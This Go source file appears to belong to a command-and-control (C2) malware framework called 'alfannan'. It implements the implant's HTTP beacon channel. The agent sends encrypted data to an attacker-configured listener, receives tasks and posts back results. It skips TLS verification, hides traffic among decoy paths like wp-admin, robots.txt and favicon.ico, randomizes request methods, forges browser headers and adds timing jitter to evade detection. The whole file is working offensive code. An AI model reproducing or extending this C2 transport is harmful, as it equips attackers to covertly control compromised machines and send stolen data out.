package c2

import (
	"bytes"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"net/http"

	"time"

	"alfannan/core"
)

type HTTPProtocol struct {
	Config    core.C2Config
	Crypto    *CryptoManager
	Client    *http.Client
	Endpoints []string
}

func NewHTTPProtocol(cfg core.C2Config) *HTTPProtocol {
	tr := &http.Transport{
		TLSClientConfig: &tls.Config{
			InsecureSkipVerify: true,
		},
		MaxIdleConns:    10,
		IdleConnTimeout: 30 * time.Second,
	}

	return &HTTPProtocol{
		Config: cfg,
		Client: &http.Client{
			Transport: tr,
			Timeout:   time.Duration(30) * time.Second,
		},
		Endpoints: []string{
			"/index.php", "/api/v1/status", "/wp-admin/admin-ajax.php",
			"/js/analytics.js", "/css/style.css", "/.well-known/",
			"/robots.txt", "/sitemap.xml", "/favicon.ico",
			"/images/logo.png", "/assets/main.js", "/api/health",
		},
		Crypto: NewCryptoManager(cfg.PSK),
	}
}

func (p *HTTPProtocol) Beacon(agent *Agent) ([]Task, error) {
	agentData, err := json.Marshal(agent)
	if err != nil {
		return nil, err
	}

	encrypted, err := p.Crypto.Encrypt(agentData)
	if err != nil {
		return nil, err
	}

	endpoint := p.selectEndpoint()
	url := fmt.Sprintf("%s://%s:%d%s", p.scheme(), p.Config.ListenAddr, p.Config.ListenPort, endpoint)

	var body bytes.Buffer
	body.WriteString(encrypted)

	req, err := http.NewRequest(p.randomMethod(), url, &body)
	if err != nil {
		return nil, err
	}

	p.setHeaders(req)
	p.setJA3Fingerprint(req)

	resp, err := p.Client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	respBody, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}

	if len(respBody) == 0 {
		return nil, nil
	}

	decrypted, err := p.Crypto.Decrypt(string(respBody))
	if err != nil {
		return nil, nil
	}

	var tasks []Task
	if err := json.Unmarshal(decrypted, &tasks); err != nil {
		return nil, err
	}

	return tasks, nil
}

func (p *HTTPProtocol) SendResult(result *Result) error {
	resultData, err := json.Marshal(result)
	if err != nil {
		return err
	}

	encrypted, err := p.Crypto.Encrypt(resultData)
	if err != nil {
		return err
	}

	endpoint := p.selectEndpoint()
	url := fmt.Sprintf("%s://%s:%d%s", p.scheme(), p.Config.ListenAddr, p.Config.ListenPort, endpoint)

	var body bytes.Buffer
	body.WriteString(encrypted)

	req, err := http.NewRequest("POST", url, &body)
	if err != nil {
		return err
	}

	p.setHeaders(req)

	resp, err := p.Client.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()

	return nil
}

func (p *HTTPProtocol) scheme() string {
	if p.Config.CertFile != "" {
		return "https"
	}
	return "http"
}

func (p *HTTPProtocol) selectEndpoint() string {
	n := time.Now().UnixNano()
	idx := int(n) % len(p.Endpoints)
	return p.Endpoints[idx]
}

func (p *HTTPProtocol) randomMethod() string {
	methods := []string{"GET", "POST", "PUT", "PATCH"}
	n := time.Now().UnixNano()
	return methods[int(n)%len(methods)]
}

func (p *HTTPProtocol) setHeaders(req *http.Request) {
	req.Header.Set("User-Agent", p.Config.UserAgent)
	req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
	req.Header.Set("Accept-Language", "en-US,en;q=0.5")
	req.Header.Set("Cache-Control", "no-cache")
	req.Header.Set("Pragma", "no-cache")
}

func (p *HTTPProtocol) setJA3Fingerprint(req *http.Request) {
	if p.Config.JA3Signature != "" {
		req.Header.Set("X-JA3", p.Config.JA3Signature)
	}
}

func (p *HTTPProtocol) JitterDelay() time.Duration {
	if p.Config.JitterMax <= 0 {
		return time.Duration(p.Config.SleepTime) * time.Millisecond
	}
	base := p.Config.SleepTime
	jitter := time.Now().UnixNano() % int64(p.Config.JitterMax-p.Config.JitterMin+1)
	return time.Duration(base+int(jitter)) * time.Millisecond
}


